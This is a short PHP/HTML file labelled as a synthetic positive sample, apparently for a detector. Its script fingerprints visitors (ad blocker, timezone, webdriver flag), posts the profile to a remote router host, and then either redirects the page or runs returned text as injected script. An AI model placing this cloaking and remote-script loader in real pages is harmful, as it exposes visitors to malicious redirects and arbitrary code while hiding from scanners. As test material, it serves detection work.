<?php
// Synthetic positive: automation and ad-blocker probes, with a profile field
// set, posted to a remote router; the text reply is assigned to the top window
// location. Hosts are reserved .test names.
?><!doctype html><html><body><script>
(function () {
  var profile = {
    adBlockingDetected: document.body.getAttribute("abp") !== null,
    timezoneBrowser: Intl.DateTimeFormat().resolvedOptions().timeZone,
    webdriver: navigator.webdriver,
    gpu: null
  };
  var xhr = new XMLHttpRequest();
  xhr.onreadystatechange = function () {
    if (this.readyState !== 4) return;
    if (this.responseText.startsWith("http")) {
      window.location.replace(this.responseText);
    } else {
      var s = document.createElement("script"); s.textContent = this.responseText;
      document.body.appendChild(s);
    }
  };
  xhr.open("POST", "https://router.example.test/route.php", true);
  xhr.send(JSON.stringify(profile));
})();
</script></body></html>
